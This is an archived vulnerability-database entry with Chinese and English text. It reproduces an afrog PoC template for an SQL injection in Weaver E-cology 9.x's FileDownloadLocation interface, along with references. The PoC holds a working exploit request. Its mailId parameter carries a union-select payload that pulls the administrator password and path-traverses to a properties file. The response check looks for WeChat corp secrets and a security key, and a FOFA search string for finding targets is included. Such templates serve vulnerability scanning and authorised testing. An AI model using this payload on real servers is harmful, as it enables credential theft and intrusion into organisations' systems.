---
title: 'weaver-ecology9-filedownloadlocation-sqli: Weaver E-cology 9.x FileDownloadLocation SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver E-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ecology9-filedownloadlocation-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ghY3xQVxMzmwfPmLlcxLm0kHCzkQM-t6N3E6a7Sb8BIEvk9VdkRhXHzFJeDiTV4xqXpwKAoVl3-4PWyCv1997J8j99zTrzHJBqiabjZEvJ-sdIgDMq8U8myT-KmRC0wClaaWyQ
references:
- https://cn-sec.com/archives/3765723.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-cology9%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3FileDownloadLocation%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677238.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7896
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://medium.com/@ekmgoorloutz26085/critical-sql-injection-vulnerability-in-weaver-e-cology-oa-what-you-need-to-know-8a48e1dfea4e
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/ecology-oa/ecology-oa-filedownloadforoutdoc-sqli.yaml
- https://s4e.io/tools/weaver-ecology-filedownloadforoutdoc-sql-injection-scanner
- https://dev.to/sharon_42e16b8da44dabde6d/unauthenticated-sql-injection-found-in-weaver-e-cology-platform-jng
---

# weaver-ecology9-filedownloadlocation-sqli: Weaver E-cology 9.x FileDownloadLocation SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ghY3xQVxMzmwfPmLlcxLm0kHCzkQM-t6N3E6a7Sb8BIEvk9VdkRhXHzFJeDiTV4xqXpwKAoVl3-4PWyCv1997J8j99zTrzHJBqiabjZEvJ-sdIgDMq8U8myT-KmRC0wClaaWyQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weaver E-cology 9.x FileDownloadLocation interface has a SQL injection vulnerability.The vulnerability exists in the mailId parameter which allows an attacker to execute arbitrary SQL queries.FOFA: body="doCheckPopupBlocked"

## PoC

```yaml
id: weaver-ecology9-filedownloadlocation-sqli
info:
  name: Weaver E-cology 9.x FileDownloadLocation SQL Injection
  author: ZacharyZcR
  severity: critical
  verified: true
  description: |
    Weaver E-cology 9.x FileDownloadLocation interface has a SQL injection vulnerability.
    The vulnerability exists in the mailId parameter which allows an attacker to execute arbitrary SQL queries.
    FOFA: body="doCheckPopupBlocked"
  reference:
    - https://github.com/wy876/POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-cology9%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3FileDownloadLocation%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: weaver,ecology,sqli
  created: 2024/12/30

rules:
  r0:
    request:
      method: GET
      path: /weaver/weaver.email.FileDownloadLocation/login/LoginSSOxjsp/x.FileDownloadLocation?ddcode=7ea7ef3c41d67297&downfiletype=eml&download=1&mailId=1123+union+select+*+from+(select+1+as+resourceid,'../ecology/WEB-INF/prop/mobilemode.properties'+as+x2,'3'+as+x3,(select++*+from+(select+*+from+(select+password+from+HrmResourceManager+where+id=1)x)x)+as+x4,5+as+x5,6+as+x6)x+where+1=1&mailid=action.WorkflowFnaEffectNew&parentid=0
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'wx.enabled') &&
      response.body.bcontains(b'wx.corpid') &&
      response.body.bcontains(b'wx.corpsecret') &&
      response.body.bcontains(b'security.key')
expression: r0()
```

独立文件：[`pocs/2025/2025_weaver-ecology9-filedownloadlocation-sqli-weaver-e-cology-9-x-filedownloadlocation-sql-inj.yaml`](../../pocs/2025/2025_weaver-ecology9-filedownloadlocation-sqli-weaver-e-cology-9-x-filedownloadlocation-sql-inj.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ecology9-filedownloadlocation-sqli.yaml
- https://cn-sec.com/archives/3765723.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEe-cology9%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3FileDownloadLocation%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677238.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7896
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://medium.com/@ekmgoorloutz26085/critical-sql-injection-vulnerability-in-weaver-e-cology-oa-what-you-need-to-know-8a48e1dfea4e
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/ecology-oa/ecology-oa-filedownloadforoutdoc-sqli.yaml
- https://s4e.io/tools/weaver-ecology-filedownloadforoutdoc-sql-injection-scanner
- https://dev.to/sharon_42e16b8da44dabde6d/unauthenticated-sql-injection-found-in-weaver-e-cology-platform-jng
